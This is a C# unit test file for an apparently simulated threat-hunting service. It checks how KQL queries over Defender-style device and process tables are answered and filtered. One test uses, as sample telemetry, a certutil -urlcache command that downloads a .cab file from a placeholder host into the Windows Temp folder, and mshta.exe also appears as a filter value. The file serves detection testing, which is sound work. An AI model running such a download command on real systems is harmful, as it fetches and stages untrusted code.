using System.Text.Json.Nodes;
using LibreDevOps.Ldo.Demo.Hunting;
using LibreDevOps.Ldo.MicrosoftCloud.Hunting;
using LibreDevOps.Ldo.MicrosoftCloud.Kql;

namespace LibreDevOps.Ldo.Demo.Tests.Hunting;

[TestClass]
public sealed class DemoHuntsTests
{
    private static readonly DateTimeOffset Morning = new(2026, 12, 15, 9, 30, 0, TimeSpan.Zero);

    [TestMethod]
    public void The_answer_is_in_graphs_shape_with_typed_columns_and_cells()
    {
        JsonObject answer = DemoHunts.Answer(DemoTenant.SampleHunt, Morning);

        Assert.AreEqual("""{"name":"Logons","type":"Int64"}""", answer["schema"]![1]!.ToJsonString());
        Assert.AreEqual("""{"AccountName":"a.fraser","Logons":41,"Devices":3,"LastSeen":"2026-12-15T09:14:00Z"}""", answer["results"]![0]!.ToJsonString());
    }

    [TestMethod]
    public void Times_are_counted_back_from_when_it_is_asked()
    {
        JsonObject answer = DemoHunts.Answer("DeviceEvents | take 1", Morning.AddDays(3));

        Assert.AreEqual("""{"Timestamp":"2026-12-18T02:17:00Z","DeviceName":"LT-CON-0142","AccountName":"t.nakamura"}""", answer["results"]![0]!.ToJsonString());
    }

    [TestMethod]
    [DataRow("DeviceTvmSoftwareVulnerabilities | take 5", "DeviceName Missing", 3)]
    [DataRow("// first\nDeviceTvmSecureConfigurationAssessment\n| distinct DeviceName", "DeviceName", 0)]
    [DataRow("DeviceEvents | where Timestamp > ago(1d)", "Timestamp DeviceName AccountName", 1)]
    [DataRow("SomeOtherTable | take 1", "AccountName Logons Devices LastSeen", 4)]
    [DataRow("", "AccountName Logons Devices LastSeen", 4)]
    public void The_answer_goes_by_the_table_the_query_starts_with(string query, string columns, int rows)
    {
        JsonObject answer = DemoHunts.Answer(query, Morning);

        Assert.AreEqual(columns, string.Join(' ', answer["schema"]!.AsArray().Select(column => column!["name"]!.GetValue<string>())));
        Assert.HasCount(rows, answer["results"]!.AsArray());
    }

    [TestMethod]
    public void The_sample_query_passes_the_checks_and_asks_for_the_columns_the_answer_has()
    {
        Assert.IsEmpty(KqlLinter.Check(DemoTenant.SampleHunt));
        foreach (JsonNode? column in DemoHunts.Answer(DemoTenant.SampleHunt, Morning)["schema"]!.AsArray())
        {
            StringAssert.Contains(DemoTenant.SampleHunt, column!["name"]!.GetValue<string>(), StringComparison.Ordinal);
        }
    }

    [TestMethod]
    public void The_where_lines_the_app_writes_from_a_cell_narrow_the_answer_and_others_are_ignored()
    {
        Assert.HasCount(2000, Rows(DemoHunts.ProcessQuery));
        string certutil = KqlFilter.Where("FileName", "String", "certutil.exe", keep: true)!;
        string notMshta = KqlFilter.Where("InitiatingProcessFileName", "String", "mshta.exe", keep: false)!;
        string first = Rows(DemoHunts.ProcessQuery)[0]!["Timestamp"]!.GetValue<string>();

        Assert.HasCount(286, Rows(DemoHunts.ProcessQuery + "\n" + certutil));
        Assert.HasCount(1500, Rows(DemoHunts.ProcessQuery + "\n" + notMshta));
        Assert.HasCount(1, Rows(DemoHunts.ProcessQuery + "\n" + KqlFilter.Where("Timestamp", "DateTime", first, keep: true)));
        Assert.HasCount(286, Rows(DemoHunts.ProcessQuery + "\n" + KqlFilter.Where("ProcessCommandLine", null, "certutil.exe -urlcache -split -f http://updates.contoso.example/agent.cab C:\\Windows\\Temp\\agent.cab", keep: true)));
        Assert.IsEmpty(Rows(DemoHunts.ProcessQuery + "\n" + KqlFilter.Where("AccountName", "String", string.Empty, keep: true)));
        Assert.HasCount(2000, Rows(DemoHunts.ProcessQuery + "\n" + KqlFilter.Where("AccountName", "String", string.Empty, keep: false)));
        Assert.HasCount(2000, Rows(DemoHunts.ProcessQuery + "\n| where Nowhere == \"x\"\n| where FileName contains \"cert\"\n| where Timestamp == datetime(nonsense)"));
    }

    // A runbook's hunt given a list before its query: the table is still the first name after the
    // lists, and a where line on a column in the list keeps the rows whose value is in it.
    [TestMethod]
    public void A_list_given_before_the_query_narrows_the_rows_to_its_values()
    {
        string device = Rows(DemoHunts.ProcessQuery)[0]!["DeviceName"]!.GetValue<string>();
        string lists = HuntInput.Let("alerts_Device", [KqlFilter.Quoted(device)!, "\"nowhere \\\" here\""]) + HuntInput.Let("none_Device", []);

        JsonArray kept = Rows(lists + DemoHunts.ProcessQuery + "\n| where DeviceName in (alerts_Device)");

        Assert.IsNotEmpty(kept);
        Assert.IsTrue(kept.All(row => row!["DeviceName"]!.GetValue<string>() == device));
        Assert.IsEmpty(Rows(lists + DemoHunts.ProcessQuery + "\n| where DeviceName in (none_Device)"));
        Assert.HasCount(2000, Rows(lists + DemoHunts.ProcessQuery + "\n| where DeviceName in (unknown_list)"));
    }

    // A value given at Run, compared whatever its case with =~, and with its case by == and !=, as
    // in KQL (the rows hold the name in capitals); an empty value matches nothing.
    [TestMethod]
    public void A_value_given_before_the_query_narrows_the_rows_by_name()
    {
        string lets = HuntInput.LetText("device", "lt-con-0142") + HuntInput.LetText("none", string.Empty);

        JsonArray kept = Rows(lets + DemoHunts.ProcessQuery + "\n| where DeviceName =~ device");

        Assert.HasCount(5, kept);
        Assert.IsTrue(kept.All(row => row!["DeviceName"]!.GetValue<string>() == "LT-CON-0142"));
        Assert.IsEmpty(Rows(lets + DemoHunts.ProcessQuery + "\n| where DeviceName == device"));
        Assert.HasCount(2000, Rows(lets + DemoHunts.ProcessQuery + "\n| where DeviceName != device"));
        Assert.HasCount(1995, Rows(HuntInput.LetText("device", "LT-CON-0142") + DemoHunts.ProcessQuery + "\n| where DeviceName != device"));
        Assert.IsEmpty(Rows(lets + DemoHunts.ProcessQuery + "\n| where DeviceName =~ none"));
        Assert.HasCount(2000, Rows(lets + DemoHunts.ProcessQuery + "\n| where DeviceName =~ \"LT-CON-0142\""));
    }

    [TestMethod]
    public void A_timespan_keeps_the_rows_whose_timestamp_falls_within_it_and_an_answer_without_one_whole()
    {
        // A process row every 41 seconds from now back: 88 in the last hour, all 2000 in a day.
        Assert.HasCount(88, DemoHunts.Answer(DemoHunts.ProcessQuery, Morning, "PT1H")["results"]!.AsArray());
        Assert.HasCount(2000, DemoHunts.Answer(DemoHunts.ProcessQuery, Morning, "P1D")["results"]!.AsArray());
        Assert.AreEqual(
            DemoHunts.Answer(DemoTenant.SampleHunt, Morning)["results"]!.ToJsonString(),
            DemoHunts.Answer(DemoTenant.SampleHunt, Morning, "PT1H")["results"]!.ToJsonString());
    }

    private static JsonArray Rows(string query) => DemoHunts.Answer(query, Morning)["results"]!.AsArray();
}
